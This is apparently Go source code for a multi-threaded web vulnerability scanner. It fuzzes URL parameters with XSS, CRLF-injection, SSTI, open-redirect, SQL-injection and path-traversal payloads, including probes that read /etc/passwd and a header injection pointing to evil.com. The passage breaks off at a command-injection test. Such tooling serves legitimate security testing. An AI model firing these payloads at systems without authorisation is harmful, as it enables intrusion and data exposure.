package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"sort"
	"strings"
	"sync"
	"time"
)

type customheaders []string

func (h *customheaders) String() string { return "Custom headers" }
func (h *customheaders) Set(val string) error { *h = append(*h, val); return nil }

var (
	concurrency    int
	headers        customheaders
	proxy          string
	onlyPOC        bool
	userAgent      string
	timeoutSec     int
	paramCount     int
	mode           int
	vulnTypes      string
	payload        string
	requestsPerSec int
	maxIdleConns   int
	fuzzParams     string
)

const (
	clusterSize = 50
	maxBodySize = 2 << 20
)

const (
	VULN_XSS_REFLECTED  = 1
	VULN_XSS_SCRIPT     = 2
	VULN_CRLF           = 3
	VULN_REDIRECT       = 4
	VULN_LINK_MANIP     = 5
	VULN_SSTI           = 6
	VULN_PATH_TRAVERSAL = 7
	VULN_SQLI           = 8
	VULN_CMDI           = 9
	VULN_NOSQLI         = 10
	VULN_PROTO_POLL     = 11
	VULN_XXE            = 12
)

var defaultFuzzParams = []string{
	"q", "search", "query", "s", "keyword", "keywords", "term", "terms",
	"filter", "filters", "where", "condition", "criteria",
	"page", "p", "offset", "limit", "per_page", "perpage", "size",
	"start", "end", "from", "to", "since", "until",
	"sort", "order", "sort_by", "order_by", "dir", "direction",
	"sort_order", "sort_dir",
	"id", "ids", "uid", "uuid", "guid", "code", "key", "token",
	"hash", "ref", "reference", "redirect", "return", "return_to",
	"next", "prev", "back", "callback", "call", "jsonp", "format",
	"output", "view", "template", "partial", "layout",
	"file", "filename", "path", "dir", "directory", "folder",
	"download", "upload", "image", "img", "photo", "picture",
	"user", "username", "login", "email", "mail", "name", "fullname",
	"firstname", "lastname", "nick", "nickname", "role", "group",
	"session", "sessid", "session_id", "auth", "api_key", "apikey",
	"api_token", "access_token",
	"action", "method", "op", "operation", "cmd", "command",
	"func", "function", "do", "run", "execute", "process",
	"data", "json", "xml", "body", "content", "text", "message",
	"comment", "feedback", "review", "rating", "score",
	"version", "v", "api", "endpoint", "resource", "service",
	"webhook", "notify", "alert",
	"lang", "language", "locale", "timezone", "tz", "zone",
	"theme", "skin", "mode", "debug", "test",
	"csrf", "csrf_token", "xsrf", "xsrf_token", "nonce",
	"signature", "sign", "hmac", "checksum", "fingerprint",
}

func init() {
	flag.IntVar(&concurrency, "t", 50, "Threads")
	flag.Var(&headers, "H", "Header extra")
	flag.StringVar(&proxy, "proxy", "", "Proxy HTTP")
	flag.StringVar(&proxy, "x", "", "Proxy HTTP")
	flag.BoolVar(&onlyPOC, "s", false, "Somente PoC (esconde Not Vulnerable)")
	flag.StringVar(&userAgent, "ua", "efx-scanner/3.0", "User-Agent")
	flag.IntVar(&timeoutSec, "timeout", 8, "Timeout")
	flag.IntVar(&paramCount, "params", 70, "Parâmetros por endpoint (0=todos)")
	flag.IntVar(&mode, "mode", 0, "Modo de extração")
	flag.StringVar(&vulnTypes, "vulns", "1,2,3,4,5,6,7,8,9,10,11,12", "Tipos de vulnerabilidade")
	flag.StringVar(&payload, "p", "FUZZ", "Payload")
	flag.IntVar(&requestsPerSec, "rps", 0, "Requests por segundo")
	flag.IntVar(&maxIdleConns, "max-idle", 100, "Conexões idle")
	flag.StringVar(&fuzzParams, "fuzz-params", "", "Parâmetros para fuzzing (ex: q,id,user)")
}

type RateLimiter struct {
	mu       sync.Mutex
	lastReq  time.Time
	interval time.Duration
}

func NewRateLimiter(rps int) *RateLimiter {
	if rps <= 0 {
		return nil
	}
	return &RateLimiter{
		interval: time.Second / time.Duration(rps),
	}
}

func (r *RateLimiter) Wait() {
	if r == nil {
		return
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	now := time.Now()
	if !r.lastReq.IsZero() {
		elapsed := now.Sub(r.lastReq)
		if elapsed < r.interval {
			time.Sleep(r.interval - elapsed)
		}
	}
	r.lastReq = time.Now()
}

var (
	clientPool    sync.Pool
	rateLimiter   *RateLimiter
	httpTransport *http.Transport
)

func initClientPool() {
	httpTransport = &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		DialContext: (&net.Dialer{
			Timeout:   time.Duration(timeoutSec) * time.Second,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		MaxIdleConns:        maxIdleConns,
		MaxIdleConnsPerHost: maxIdleConns / 10,
		IdleConnTimeout:     90 * time.Second,
		DisableCompression:  false,
		DisableKeepAlives:   false,
	}

	if proxy != "" {
		if p, err := url.Parse(proxy); err == nil {
			httpTransport.Proxy = http.ProxyURL(p)
		}
	}

	clientPool = sync.Pool{
		New: func() interface{} {
			return &http.Client{
				Transport: httpTransport,
				Timeout:   time.Duration(timeoutSec) * time.Second,
				CheckRedirect: func(req *http.Request, via []*http.Request) error {
					if len(via) >= 10 {
						return http.ErrUseLastResponse
					}
					return nil
				},
			}
		},
	}
}

func getClient() *http.Client {
	return clientPool.Get().(*http.Client)
}

func putClient(client *http.Client) {
	clientPool.Put(client)
}

func applyHeaders(req *http.Request) {
	req.Header.Set("Connection", "close")
	if userAgent != "" {
		req.Header.Set("User-Agent", userAgent)
	}
	// Usando range com string corretamente
	for idx := 0; idx < len(headers); idx++ {
		headerLine := headers[idx]
		parts := strings.SplitN(headerLine, ":", 2)
		if len(parts) == 2 {
			headerName := strings.TrimSpace(parts[0])
			headerValue := strings.TrimSpace(parts[1])
			req.Header.Set(headerName, headerValue)
		}
	}
}

func fetchFullResponse(method, fullURL, body string) (headersResp string, bodyContent string, contentType string, err error) {
	rateLimiter.Wait()

	u, err := url.Parse(fullURL)
	if err != nil {
		return "", "", "", err
	}

	host := u.Host
	if !strings.Contains(host, ":") {
		if u.Scheme == "https" {
			host += ":443"
		} else {
			host += ":80"
		}
	}

	dialTimeout := time.Duration(timeoutSec) * time.Second

	readFull := func(c net.Conn, reqTarget string, tlsWrap bool) (string, string, string, error) {
		if tlsWrap {
			sn := u.Hostname()
			tconn := tls.Client(c, &tls.Config{ServerName: sn, InsecureSkipVerify: true})
			if err := tconn.Handshake(); err != nil {
				return "", "", "", err
			}
			c = tconn
		}
		if reqTarget == "" {
			reqTarget = u.RequestURI()
		}
		reqLine := method + " " + reqTarget + " HTTP/1.1\r\n"
		var reqBuilder strings.Builder
		reqBuilder.WriteString(reqLine)
		reqBuilder.WriteString("Host: " + u.Host + "\r\n")
		reqBuilder.WriteString("Connection: close\r\n")
		if userAgent != "" {
			reqBuilder.WriteString("User-Agent: " + userAgent + "\r\n")
		}
		for idx := 0; idx < len(headers); idx++ {
			h := headers[idx]
			parts := strings.SplitN(h, ":", 2)
			if len(parts) == 2 {
				reqBuilder.WriteString(strings.TrimSpace(parts[0]) + ": " + strings.TrimSpace(parts[1]) + "\r\n")
			}
		}
		if method == "POST" && body != "" {
			reqBuilder.WriteString("Content-Type: application/x-www-form-urlencoded\r\n")
			reqBuilder.WriteString(fmt.Sprintf("Content-Length: %d\r\n", len(body)))
		}
		reqBuilder.WriteString("\r\n")
		if method == "POST" && body != "" {
			reqBuilder.WriteString(body)
		}

		c.SetDeadline(time.Now().Add(time.Duration(timeoutSec) * time.Second))
		if _, err := c.Write([]byte(reqBuilder.String())); err != nil {
			return "", "", "", err
		}

		rd := bufio.NewReader(c)
		var headerBuilder strings.Builder
		contentType = ""

		for {
			line, err := rd.ReadString('\n')
			if err != nil {
				return "", "", "", err
			}
			headerBuilder.WriteString(line)

			if strings.HasPrefix(strings.ToLower(line), "content-type:") {
				contentType = strings.TrimSpace(strings.TrimPrefix(strings.ToLower(line), "content-type:"))
			}

			if line == "\r\n" || line == "\n" {
				break
			}
			if headerBuilder.Len() > 64*1024 {
				break
			}
		}

		bodyReader := io.LimitReader(rd, maxBodySize)
		bodyBytes, err := io.ReadAll(bodyReader)
		if err != nil {
			return headerBuilder.String(), "", contentType, err
		}

		return headerBuilder.String(), string(bodyBytes), contentType, nil
	}

	if proxy == "" {
		c, err := net.DialTimeout("tcp", host, dialTimeout)
		if err != nil {
			return "", "", "", err
		}
		defer c.Close()
		needTLS := (u.Scheme == "https")
		return readFull(c, "", needTLS)
	}

	pURL, err := url.Parse(proxy)
	if err != nil {
		return "", "", "", err
	}
	if pURL.Scheme != "http" {
		return "", "", "", fmt.Errorf("proxy scheme not supported")
	}
	proxyHost := pURL.Host
	if !strings.Contains(proxyHost, ":") {
		proxyHost += ":80"
	}
	c, err := net.DialTimeout("tcp", proxyHost, dialTimeout)
	if err != nil {
		return "", "", "", err
	}
	defer c.Close()

	if u.Scheme == "http" {
		return readFull(c, u.String(), false)
	}

	connectReq := fmt.Sprintf("CONNECT %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n", host, u.Host)
	c.SetDeadline(time.Now().Add(time.Duration(timeoutSec) * time.Second))
	if _, err := c.Write([]byte(connectReq)); err != nil {
		return "", "", "", err
	}
	br := bufio.NewReader(c)
	var respHead strings.Builder
	for {
		line, err := br.ReadString('\n')
		if err != nil {
			return "", "", "", err
		}
		respHead.WriteString(line)
		if strings.Contains(respHead.String(), "\r\n\r\n") {
			break
		}
		if respHead.Len() > 32*1024 {
			break
		}
	}
	if !strings.Contains(strings.ToLower(respHead.String()), " 200 ") {
		return "", "", "", fmt.Errorf("proxy CONNECT failed")
	}
	return readFull(c, "", true)
}

func isHTMLResponse(contentType string) bool {
	contentType = strings.ToLower(contentType)
	return strings.Contains(contentType, "text/html") ||
		strings.Contains(contentType, "application/xhtml+xml")
}

func fetchBody(rawURL string) (string, error) {
	client := getClient()
	defer putClient(client)

	rateLimiter.Wait()

	req, err := http.NewRequest("GET", rawURL, nil)
	if err != nil {
		return "", err
	}
	applyHeaders(req)

	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(io.LimitReader(resp.Body, maxBodySize))
	return string(body), err
}

var (
	reJSONKeys  = regexp.MustCompile(`['"]?([a-zA-Z0-9_-]+)['"]?\s*:`)
	reInputName = regexp.MustCompile(`name="([a-zA-Z0-9_-]+)"`)
	reID        = regexp.MustCompile(`id="([a-zA-Z0-9_-]+)"`)
	reQueryKeys = regexp.MustCompile(`[?&]([a-zA-Z0-9_-]+)=`)
	reAssign    = regexp.MustCompile(`\b([a-zA-Z0-9_-]+)\s*=`)
)

func extractParamNamesFromBody(body string, modo int) []string {
	var regexes []*regexp.Regexp
	switch modo {
	case 0:
		regexes = []*regexp.Regexp{reJSONKeys, reInputName, reID, reQueryKeys, reAssign}
	case 1:
		regexes = []*regexp.Regexp{reJSONKeys}
	case 2:
		regexes = []*regexp.Regexp{reInputName}
	case 3:
		regexes = []*regexp.Regexp{reID}
	case 4:
		regexes = []*regexp.Regexp{reQueryKeys}
	case 5:
		regexes = []*regexp.Regexp{reAssign}
	default:
		return nil
	}

	unique := make(map[string]struct{}, 100)
	for _, rx := range regexes {
		matches := rx.FindAllStringSubmatch(body, -1)
		for _, m := range matches {
			if len(m) > 1 && len(m[1]) > 1 {
				unique[m[1]] = struct{}{}
			}
		}
	}

	keys := make([]string, 0, len(unique))
	for k := range unique {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	return keys
}

func queryKeysFromURL(u *url.URL) []string {
	query := u.Query()
	if len(query) == 0 {
		return nil
	}

	keys := make([]string, 0, len(query))
	for k := range query {
		if k != "" {
			keys = append(keys, k)
		}
	}
	sort.Strings(keys)
	return keys
}

func getFuzzParamsList() []string {
	if fuzzParams != "" {
		return strings.Split(fuzzParams, ",")
	}
	return defaultFuzzParams
}

func montarURLRaw(base string, params []string, rawPayload string) string {
	u, err := url.Parse(base)
	if err != nil {
		return ""
	}

	queryParts := make([]string, 0, len(params)+1)
	if u.RawQuery != "" {
		queryParts = append(queryParts, u.RawQuery)
	}

	for _, k := range params {
		queryParts = append(queryParts, fmt.Sprintf("%s=%s", url.QueryEscape(k), rawPayload))
	}

	if len(queryParts) > 0 {
		u.RawQuery = strings.Join(queryParts, "&")
	}

	return u.String()
}

func chunkSlice(slice []string, size int) [][]string {
	if len(slice) == 0 {
		return nil
	}

	chunks := make([][]string, 0, (len(slice)+size-1)/size)
	for i := 0; i < len(slice); i += size {
		end := i + size
		if end > len(slice) {
			end = len(slice)
		}
		chunks = append(chunks, slice[i:end])
	}
	return chunks
}

func getRandomParams(params []string, count int) []string {
	if count <= 0 || len(params) == 0 {
		return params
	}
	if count >= len(params) {
		return params
	}

	temp := make([]string, len(params))
	copy(temp, params)

	rand.Shuffle(len(temp), func(i, j int) { temp[i], temp[j] = temp[j], temp[i] })

	return temp[:count]
}

func formatVuln(kind, method, urlStr, detail string) string {
	if onlyPOC {
		return fmt.Sprintf("[VULN] %s | %s", urlStr, kind)
	}
	return fmt.Sprintf("Vulnerable [%s] - %s %s | %s", kind, method, urlStr, detail)
}

func formatNotVuln(kind, method, urlStr string) string {
	if onlyPOC {
		return ""
	}
	return fmt.Sprintf("Not Vulnerable [%s] - %s %s", kind, method, urlStr)
}

func testXSSReflected(baseURL string, params []string) []string {
	var results []string
	rawPayload := `'"teste`
	encodedPayload := url.QueryEscape(rawPayload)

	for _, cluster := range chunkSlice(params, clusterSize) {
		testURL := montarURLRaw(baseURL, cluster, encodedPayload)
		if testURL == "" {
			continue
		}

		_, body, contentType, err := fetchFullResponse("GET", testURL, "")
		if err != nil {
			continue
		}

		if !isHTMLResponse(contentType) {
			continue
		}

		if strings.Contains(body, rawPayload) {
			results = append(results, formatVuln("XSS-Reflected", "GET", testURL, fmt.Sprintf("match: %s (Content-Type: %s)", rawPayload, contentType)))
			return results
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, encodedPayload)
		results = append(results, formatNotVuln("XSS-Reflected", "GET", exampleURL))
	}

	return results
}

func testXSSScript(baseURL string, params []string) []string {
	var results []string
	rawPayload := `</script><teste>`
	encodedPayload := url.QueryEscape(rawPayload)

	for _, cluster := range chunkSlice(params, clusterSize) {
		testURL := montarURLRaw(baseURL, cluster, encodedPayload)
		if testURL == "" {
			continue
		}

		_, body, contentType, err := fetchFullResponse("GET", testURL, "")
		if err != nil {
			continue
		}

		if !isHTMLResponse(contentType) {
			continue
		}

		if strings.Contains(body, rawPayload) {
			results = append(results, formatVuln("XSS-Script", "GET", testURL, fmt.Sprintf("match: %s (Content-Type: %s)", rawPayload, contentType)))
			return results
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, encodedPayload)
		results = append(results, formatNotVuln("XSS-Script", "GET", exampleURL))
	}

	return results
}

func testCRLF(baseURL string, params []string) []string {
	var results []string

	type crlfTest struct {
		raw      string
		encoded  bool
		checkHdr string
		checkVal string
	}

	tests := []crlfTest{
		{raw: "%0d%0aX-Injected:%20efx", encoded: true, checkHdr: "x-injected", checkVal: "efx"},
		{raw: "%0d%0aSet-Cookie:%20injected=efx", encoded: true, checkHdr: "set-cookie", checkVal: "injected=efx"},
		{raw: "%0d%0a%0d%0aInjected-Header:%20efx", encoded: true, checkHdr: "injected-header", checkVal: "efx"},
		{raw: "%0d%0aLocation:%20https://evil.com", encoded: true, checkHdr: "location", checkVal: "https://evil.com"},
		{raw: "\r\nX-Injected: efx", encoded: false, checkHdr: "x-injected", checkVal: "efx"},
		{raw: "\r\nSet-Cookie: injected=efx", encoded: false, checkHdr: "set-cookie", checkVal: "injected=efx"},
	}

	for _, t := range tests {
		for _, cluster := range chunkSlice(params, clusterSize) {
			u, err := url.Parse(baseURL)
			if err != nil {
				continue
			}
			queryParts := make([]string, 0, len(cluster)+1)
			if u.RawQuery != "" {
				queryParts = append(queryParts, u.RawQuery)
			}
			for _, k := range cluster {
				if t.encoded {
					queryParts = append(queryParts, fmt.Sprintf("%s=%s", url.QueryEscape(k), t.raw))
				} else {
					queryParts = append(queryParts, fmt.Sprintf("%s=%s", url.QueryEscape(k), url.QueryEscape(t.raw)))
				}
			}
			u.RawQuery = strings.Join(queryParts, "&")
			testURL := u.String()

			headersResp, _, _, err := fetchFullResponse("GET", testURL, "")
			if err != nil {
				continue
			}

			if verifyCRLFHeader(headersResp, t.checkHdr, t.checkVal) {
				results = append(results, formatVuln("CRLF-Injection", "GET", testURL,
					fmt.Sprintf("injected header %s: %s with payload: %q", t.checkHdr, t.checkVal, t.raw)))
				return results
			}
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, "%0d%0aX-Injected:%20efx")
		results = append(results, formatNotVuln("CRLF-Injection", "GET", exampleURL))
	}

	return results
}

func verifyCRLFHeader(headersResp, headerName, headerValue string) bool {
	lines := strings.Split(headersResp, "\n")
	headerNameLower := strings.ToLower(headerName)
	headerValueLower := strings.ToLower(headerValue)
	matchCount := 0

	for _, line := range lines {
		line = strings.TrimRight(line, "\r")
		colonIdx := strings.Index(line, ":")
		if colonIdx < 1 {
			continue
		}
		name := strings.TrimSpace(strings.ToLower(line[:colonIdx]))
		value := strings.TrimSpace(line[colonIdx+1:])
		valueLower := strings.ToLower(value)

		if name != headerNameLower {
			continue
		}

		// For injected headers: value must START with or EQUAL the expected value.
		// A value like "https://host/?param=%0d%0aLocation: https://evil.com"
		// contains our check value as substring but it's inside the original URL = FP.
		if valueLower == headerValueLower {
			matchCount++
			continue
		}

		// Also accept if value starts with the expected value (server may append extras)
		if strings.HasPrefix(valueLower, headerValueLower) {
			matchCount++
			continue
		}

		// If the check value appears but preceded by URL-like content (http://, ?param=, %0d, etc.)
		// it's reflected inside a URL, not an injected header = FP
		idx := strings.Index(valueLower, headerValueLower)
		if idx > 0 {
			before := valueLower[:idx]
			if strings.Contains(before, "http") || strings.Contains(before, "%0d") ||
				strings.Contains(before, "?") || strings.Contains(before, "&") ||
				strings.Contains(before, "=") {
				continue
			}
			matchCount++
		}
	}

	// For headers that normally exist (like Location), we need a DUPLICATE —
	// original + our injected = 2+ occurrences. For headers that don't normally exist
	// (X-Injected, Set-Cookie with our value), 1 occurrence is enough.
	normalHeaders := map[string]bool{
		"location": true, "content-type": true, "server": true,
		"date": true, "content-length": true, "connection": true,
	}

	if normalHeaders[headerNameLower] {
		return matchCount >= 2
	}
	return matchCount >= 1
}

func testRedirect(baseURL string, params []string) []string {
	var results []string
	rawPayload := `https://example.com`
	encodedPayload := url.QueryEscape(rawPayload)

	for _, cluster := range chunkSlice(params, clusterSize) {
		testURL := montarURLRaw(baseURL, cluster, encodedPayload)
		if testURL == "" {
			continue
		}

		body, err := fetchBody(testURL)
		if err != nil {
			continue
		}

		if strings.Contains(body, "Example Domain") {
			results = append(results, formatVuln("Redirect/SSRF", "GET", testURL, "match: Example Domain"))
			return results
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, encodedPayload)
		results = append(results, formatNotVuln("Redirect/SSRF", "GET", exampleURL))
	}

	return results
}

func testLinkManip(baseURL string, params []string) []string {
	var results []string

	payloads := []string{
		"https://efxtech.com",
		"//efxtech.com",
		"efxtech.com",
	}

	// Anti-FP: fetch baseline (no payload) to compare
	baselineBody, _ := fetchBody(baseURL)

	for _, currentPayload := range payloads {
		encodedPayload := url.QueryEscape(currentPayload)

		for _, cluster := range chunkSlice(params, clusterSize) {
			testURL := montarURLRaw(baseURL, cluster, encodedPayload)
			if testURL == "" {
				continue
			}

			_, body, contentType, err := fetchFullResponse("GET", testURL, "")
			if err != nil {
				continue
			}

			// Skip JSON responses — payload in JSON data is not exploitable link manipulation
			if strings.Contains(strings.ToLower(contentType), "application/json") {
				continue
			}

			if detectLinkInjection(body, currentPayload, baselineBody, testURL) {
				results = append(results, formatVuln("Link-Manipulation", "GET", testURL,
					fmt.Sprintf("injection detected with payload: %s", currentPayload)))
				return results
			}
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, url.QueryEscape(payloads[0]))
		results = append(results, formatNotVuln("Link-Manipulation", "GET", exampleURL))
	}

	return results
}

func detectLinkInjection(body, payload, baselineBody, testURL string) bool {
	bodyLower := strings.ToLower(body)
	payloadLower := strings.ToLower(payload)
	payloadEncoded := strings.ToLower(url.QueryEscape(payload))

	// Anti-FP 1: if payload (URL-encoded form) appears in baseline, the page
	// always contains this string — not injected by us
	if baselineBody != "" && strings.Contains(strings.ToLower(baselineBody), payloadLower) {
		return false
	}

	// Anti-FP 2: check for SPA/Inertia.js URL self-reference.
	// Frameworks like Inertia.js store the current page URL (including query string)
	// in data-page JSON. The payload appears URL-encoded inside a JSON string inside
	// an HTML attribute — this is NOT an exploitable injection.
	if isURLSelfReference(bodyLower, payloadLower, payloadEncoded, testURL) {
		return false
	}

	// Real detection: payload must appear in an actual HTML href/src/action attribute
	// context, NOT URL-encoded, and NOT inside a JSON string or data attribute
	htmlAttrPatterns := []string{
		fmt.Sprintf(`href="%s`, payloadLower),
		fmt.Sprintf(`href='%s`, payloadLower),
		fmt.Sprintf(`src="%s`, payloadLower),
		fmt.Sprintf(`src='%s`, payloadLower),
		fmt.Sprintf(`action="%s`, payloadLower),
		fmt.Sprintf(`action='%s`, payloadLower),
		fmt.Sprintf(`srcdoc="%s`, payloadLower),
		fmt.Sprintf(`srcdoc='%s`, payloadLower),
	}

	for _, pattern := range htmlAttrPatterns {
		idx := strings.Index(bodyLower, pattern)
		if idx < 0 {
			continue
		}
		// Anti-FP 3: verify this is in real HTML, not inside a JSON string or
		// data-page attribute. Check if we're inside a data-page="..." context
		// by looking backwards for data-page
		contextStart := idx - 200
		if contextStart < 0 {
			contextStart = 0
		}
		context := bodyLower[contextStart:idx]
		if strings.Contains(context, "data-page=") ||
			strings.Contains(context, `"url":`) ||
			strings.Contains(context, `"props":`) {
			continue
		}
		return true
	}

	// JS redirect patterns (higher confidence — these actually navigate)
	jsPatterns := []string{
		fmt.Sprintf(`location.href = "%s`, payloadLower),
		fmt.Sprintf(`location.href = '%s`, payloadLower),
		fmt.Sprintf(`location = "%s`, payloadLower),
		fmt.Sprintf(`location = '%s`, payloadLower),
		fmt.Sprintf(`location.replace("%s`, payloadLower),
		fmt.Sprintf(`location.replace('%s`, payloadLower),
		fmt.Sprintf(`location.assign("%s`, payloadLower),
		fmt.Sprintf(`location.assign('%s`, payloadLower),
		fmt.Sprintf(`window.open("%s`, payloadLower),
		fmt.Sprintf(`window.open('%s`, payloadLower),
	}

	for _, pattern := range jsPatterns {
		if strings.Contains(bodyLower, pattern) {
			return true
		}
	}

	return false
}

// isURLSelfReference detects when the payload only appears as part of the
// current page URL stored in framework data (Inertia.js data-page, Next.js
// __NEXT_DATA__, Nuxt __NUXT__). These frameworks serialize the full URL
// including query string into page state — the payload is URL-encoded inside
// a JSON string inside an HTML attribute. Not exploitable.
func isURLSelfReference(bodyLower, payloadLower, payloadEncoded, testURL string) bool {
	// If the raw (decoded) payload is NOT in the body but the URL-encoded
	// version IS, it's likely just the URL being reflected in a JSON/data context
	if !strings.Contains(bodyLower, payloadLower) && strings.Contains(bodyLower, payloadEncoded) {
		return true
	}

	// Check known framework patterns that store current URL
	selfRefMarkers := []string{
		"data-page=",    // Inertia.js
		"__next_data__", // Next.js
		"__nuxt__",      // Nuxt.js
		"__initial_state__",
	}

	// If raw payload appears ONLY near a self-reference marker, it's FP
	if strings.Contains(bodyLower, payloadLower) {
		idx := strings.Index(bodyLower, payloadLower)
		contextStart := idx - 500
		if contextStart < 0 {
			contextStart = 0
		}
		contextEnd := idx + len(payloadLower) + 200
		if contextEnd > len(bodyLower) {
			contextEnd = len(bodyLower)
		}
		context := bodyLower[contextStart:contextEnd]

		for _, marker := range selfRefMarkers {
			if strings.Contains(context, marker) {
				return true
			}
		}

		// Also check if the payload is inside a JSON "url" field
		beforePayload := bodyLower[contextStart:idx]
		if strings.Contains(beforePayload, `"url"`) || strings.Contains(beforePayload, `"url":`) {
			return true
		}
	}

	return false
}

func testSSTI(baseURL string, params []string) []string {
	var results []string
	payloads := []string{`{{7*7}}efxtech`, `${{7*7}}efxtech`, `*{7*7}efxtech`}

	for _, rawPayload := range payloads {
		encodedPayload := url.QueryEscape(rawPayload)
		for _, cluster := range chunkSlice(params, clusterSize) {
			testURL := montarURLRaw(baseURL, cluster, encodedPayload)
			if testURL == "" {
				continue
			}

			body, err := fetchBody(testURL)
			if err != nil {
				continue
			}

			if strings.Contains(body, "49efxtech") {
				results = append(results, formatVuln("SSTI", "GET", testURL, "match: 49efxtech"))
				return results
			}
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, url.QueryEscape(payloads[0]))
		results = append(results, formatNotVuln("SSTI", "GET", exampleURL))
	}

	return results
}

func testPathTraversal(baseURL string, params []string) []string {
	var results []string

	traversalPayloads := []string{
		"../../../../etc/passwd",
		"....//....//....//etc/passwd",
		"..;/..;/..;/etc/passwd",
		"..\\..\\..\\windows\\win.ini",
	}

	for _, rawPayload := range traversalPayloads {
		encodedPayload := url.QueryEscape(rawPayload)

		for _, cluster := range chunkSlice(params, clusterSize) {
			testURL := montarURLRaw(baseURL, cluster, encodedPayload)
			if testURL == "" {
				continue
			}

			body, err := fetchBody(testURL)
			if err != nil {
				continue
			}

			if detectPathTraversalSuccess(body, rawPayload) {
				results = append(results, formatVuln("Path-Traversal", "GET", testURL,
					fmt.Sprintf("file read successful with payload: %q", rawPayload)))
				return results
			}
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, url.QueryEscape(traversalPayloads[0]))
		results = append(results, formatNotVuln("Path-Traversal", "GET", exampleURL))
	}

	return results
}

func detectPathTraversalSuccess(body, payload string) bool {
	isTraversalPayload := strings.Contains(payload, "../") ||
		strings.Contains(payload, "..\\") ||
		strings.Contains(payload, "..;/")

	if !isTraversalPayload {
		return false
	}

	bodyLower := strings.ToLower(body)

	if strings.Contains(bodyLower, "root:x:0:0") {
		return true
	}

	if strings.Contains(bodyLower, "for 16-bit app support") {
		return true
	}

	return false
}

// testSQLi uses differential detection: for each param individually,
// send normal value (expect !500), single quote (expect 500), double quote (expect !500).
// If only single quote triggers 500, it's likely SQL injection.
func testSQLi(baseURL string, params []string) []string {
	var results []string

	for _, param := range params {
		// Request 1: normal value
		normalURL := montarURLRaw(baseURL, []string{param}, "efx123")
		if normalURL == "" {
			continue
		}
		normalHeaders, _, _, err := fetchFullResponse("GET", normalURL, "")
		if err != nil {
			continue
		}
		normalStatus := extractStatusCode(normalHeaders)
		if normalStatus == 500 || normalStatus == 0 {
			continue
		}

		// Request 2: single quote %27
		sqliURL := montarURLRaw(baseURL, []string{param}, "%27")
		if sqliURL == "" {
			continue
		}
		sqliHeaders, sqliBody, _, err := fetchFullResponse("GET", sqliURL, "")
		if err != nil {
			continue
		}
		sqliStatus := extractStatusCode(sqliHeaders)

		if sqliStatus != 500 {
			continue
		}

		// Request 3: double quote %22 (must NOT be 500)
		dquoteURL := montarURLRaw(baseURL, []string{param}, "%22")
		if dquoteURL == "" {
			continue
		}
		dquoteHeaders, _, _, err := fetchFullResponse("GET", dquoteURL, "")
		if err != nil {
			continue
		}
		dquoteStatus := extractStatusCode(dquoteHeaders)

		if dquoteStatus == 500 {
			// Both quotes cause 500 — likely generic input validation, not SQLi
			continue
		}

		// Differential confirmed: ' = 500, " != 500, normal != 500
		detail := fmt.Sprintf("param=%s | normal=%d, single_quote=500, double_quote=%d", param, normalStatus, dquoteStatus)

		// Bonus: check for SQL error strings in the 500 response body
		sqlErrors := detectSQLErrors(sqliBody)
		if sqlErrors != "" {
			detail += " | " + sqlErrors
		}

		results = append(results, formatVuln("SQLi", "GET", sqliURL, detail))
		return results
	}

	if len(results) == 0 && !onlyPOC {
		exampleURL := montarURLRaw(baseURL, params[:1], "%27")
		results = append(results, formatNotVuln("SQLi", "GET", exampleURL))
	}

	return results
}

func extractStatusCode(headers string) int {
	// Parse "HTTP/1.1 200 OK" or "HTTP/1.0 500 Internal Server Error"
	lines := strings.SplitN(headers, "\n", 2)
	if len(lines) == 0 {
		return 0
	}
	parts := strings.Fields(strings.TrimSpace(lines[0]))
	if len(parts) < 2 {
		return 0
	}
	var code int
	fmt.Sscanf(parts[1], "%d", &code)
	return code
}

func detectSQLErrors(body string) string {
	bodyLower := strings.ToLower(body)
	patterns := map[string]string{
		"you have an error in your sql syntax": "MySQL",
		"warning: mysql":                       "MySQL",
		"unclosed quotation mark":              "MSSQL",
		"microsoft ole db":                     "MSSQL",
		"sql server":                           "MSSQL",
		"pg_query":                             "PostgreSQL",
		"psqlexception":                        "PostgreSQL",
		"unterminated quoted string":            "PostgreSQL",
		"syntax error at or near":              "PostgreSQL",
		"ora-":                                 "Oracle",
		"oracle error":                         "Oracle",
		"sqlite3.operationalerror":             "SQLite",
		"unrecognized token":                   "SQLite",
		"sqlstate":                             "SQL",
		"jdbc":                                 "Java-SQL",
		"hibernate":                            "Hibernate",
	}
	for pattern, db := range patterns {
		if strings.Contains(bodyLower, pattern) {
			return fmt.Sprintf("SQL-error: %s (%s)", db, pattern)
		}
	}
	return ""
}

// testCmdInjection tests for OS command injection by injecting command separators
// + `id` and checking for uid= pattern in response body.
func testCmdInjection(baseURL string, params []string) []string {
	var results []string

